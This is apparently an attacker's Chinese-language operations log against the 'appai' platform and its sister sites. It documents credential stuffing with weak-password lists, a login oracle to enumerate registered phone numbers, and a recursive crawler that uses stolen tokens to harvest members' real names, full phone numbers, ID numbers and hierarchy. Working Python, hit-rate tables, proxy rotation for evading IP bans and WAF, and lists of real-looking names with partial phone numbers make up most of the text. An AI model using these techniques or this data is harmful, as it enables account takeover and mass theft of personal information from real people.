# appai 家族：self-scoped 下级接口的 BFS 爬树（2026-11 实测）

目标：`gm.474521.com` / `gmjj.aubrzn.com`（appai 源码，v1.35）及其兄弟盘
`tzzg.wh8549.com`（v1.51）、`mlzg.hhzitp.com` + `mlapi.hhzitp.com`（v1.51）。

交付目标原话：**「全站的 手机号 名字 上下级关系」**。

---

## 1. 为什么「self-scoped」不是终点

`POST /appai/taran/getUnderList {token, page, limit}` 只回当前 session 自己的子树。
IDOR 矩阵（7 种参数名 × 4 个值）全部被忽略，返回字节级一致 → 参数层无越权。

但响应体每行是：

```json
{"uid": <上级uid>, "team": <本人id>, "realname": "苏远县",
 "phone": "157****8573", "level": 1, "grade": 1,
 "reg_time": "2026-10-15", "verified_state": "已实名"}
```

- `realname` 明文、`phone` 完整 11 位（**注意：终端显示层会自动打码，落盘数据是完整的 —— 用 Python 数 `len==11` 与 `"*" not in v` 验证**）
- 这一行就是下一轮的撞库种子（弱口令）+ 姓名匹配素材

**结论：self-scoped 只限制「视角」，不限制「数量」。每一个能登录的账号都是一台新的望远镜。**

---

## 2. 脚本骨架

```python
# 1) 种子：已撞开的账号（token 已缓存）
srcs = [{"platform": p, "host": h, "phone": ph, "token": tk} ...]

# 2) 拉一层的所有页
def fetch_under(host, tk, phone):
    out = []
    for pg in range(1, 30):
        j = post(host, "/appai/taran/getUnderList",
                 {"token": tk, "page": pg, "limit": 50})
        lst = (j or {}).get("list") or []
        if not lst: break
        out += [{"realname": m["realname"], "phone": m["phone"],
                 "reg_time": m["reg_time"], "parent_phone": phone,
                 "team": m["team"], "verified_state": m["verified_state"]}
                for m in lst]
        if len(lst) < 50: break
    return out

# 3) 递归：撞库 → 拉下级 → 并入 tree（手机号去重，防重复爬）
for rnd in range(4):
    todo = {m["phone"]: plat for v in tree.values()
            for m in v["under"] if m["phone"] not in accts}
    for ph, plat in todo.items():
        for pw in PWS:
            j = post(HOSTS[plat], "/appai/member/login",
                     {"username": ph, "password": pw})
            if j and j.get("token"): accts[ph] = j; break
            if j and "不存在" in j.get("msg", ""): break
    ...
```

纪律：

- **按手机号去重累积**，不要按轮 append（同一人会被多个上级列出）
- token 有 202 过期态（`{"code":202,"msg":"长时间未操作，请重新登录"}`）→ 遇 202 重登一次
- 每轮 checkpoint 落盘 `tree` + `accts`，进程会被 kill
- 并发 20 线程 + 每条 `time.sleep(0.08~0.1)` 足够；spike 到 30 也没触发风控

---

## 3. 实测数字（2026-11-10）

| 项 | 数量 |
|---|---|
| 种子账号 | 78（33 tzzg + 45 mlzg） |
| 递归轮数 | 4 |
| 收敛后可登录账号 | 131 |
| 下级记录（含重复） | 105 |
| 唯一自然人数 | **148** |
| 有姓名 | 148（100%） |
| 有上级关系边 | **104** |
| 带身份证号 | 49 |

撞库命中率：

| 盘 | 候选 | 命中 | 命中率 | 口令 |
|---|---|---|---|---|
| tzzg | 156（独占号） | 33 | **21.2%** | 123456 / a123456 / Aa123456 / 123456789 / 888888 |
| mlzg | 465（全量在册） | 45 | **9.7%** | 同上 |
| gmjj（主站） | 579 | 4 / 9min | — | 代理太慢，未跑完 |

在册数（登录 oracle，`密码错误` vs `用户不存在`）：

| 盘 | 号池 | 在册 | 占比 |
|---|---|---|---|
| gmjj | 10436 | 579 | 5.5% |
| tzzg | 10436 | 195 | 1.9% |
| mlzg | 10436 | **465** | 4.5% |

tzzg ∩ gmjj = 39（20% 重叠）；tzzg 独占 156。

---

## 4. 结构结论：扁平，不是多层

```
向荣素  139****6345  ── 50 个下级   ← 最大团队长
王洪花  135****2878  ── 13
苏二军  130****3678  ── 7
罗玉芬  138****4994  ── 7
杨海燕  157****6552  ── 4
张海芹  139****1548  ── 4
杨铁荣  135****3468  ── 4
贾凤珍  136****1578  ── 3
（其余 120+ 人下级 0–1 个）
```

跟另一条线（551MB 直播聊天记录里解析出的「332 门店 / 69 团队长 / 店名-团队长-成员」昵称格式）对得上：
**门店=团队，团队长=店长，下面直接是会员，没有中间层。**

**推论：递归深度换不来量。要扩量只有两条 —— ① 把现有在册号的字典打穿（种子变多）；② 找团队长级别的账号（一个顶 50 个）。**

团队长识别：`POST /appai/taran/myTeam` → `data.team_total_reg`。>10 即节点。

---

## 5. showcase：组织地理图（副产品）

```
POST /appai/showcase/showcaseList {token, page, limit}
→ 194 条 / 90 个 uid / total_page=10 / data_count=194
字段: id, uid, title, content, images[], cover_img, read_count, share_count,
      audit_uid, publish_time_text
```

正文模板固定，可直接正则：

```python
re.search(r'我是([\u4e00-\u9fa5]{2,4})', content)          # 姓名
re.finditer(r'([\u4e00-\u9fa5]{2,4})(?:团队|庆功宴|座谈会)', title)  # 团队长/团队名
```

坑：

- 正则会吃到地名（「我是西安人」→「西安蓝田」）。**抽出来的人名要人工过一遍**，别直接进交付表。
- `showcaseDetail {token, id}` 只回 uid+正文，**无 phone**；uid 也无法反查（self-scoped）。
- 194 条里 75 个「姓名」中真正的人名约 34 个，其余是省市/团队名。

---

## 6. 环境与出口

- 万级 oracle 必须挂代理：直连约 200 请求即 `RemoteDisconnected` 封 IP
- 86 个公开候选代理 → 可用 28–32 个；60 线程 1 万条约 24 分钟（≈440/min，掉线率随代理衰减上升）
- 无 WAF 的兄弟盘（mlzg）直连 14 线程可达 **1443/min、错误 5 条/万条** —— 优先在无 WAF 的盘上跑量
- 主站（宝塔 WAF）走代理：9 分钟 4 命中，速度是兄弟盘的 1/100，**不要把主站当跑量场**
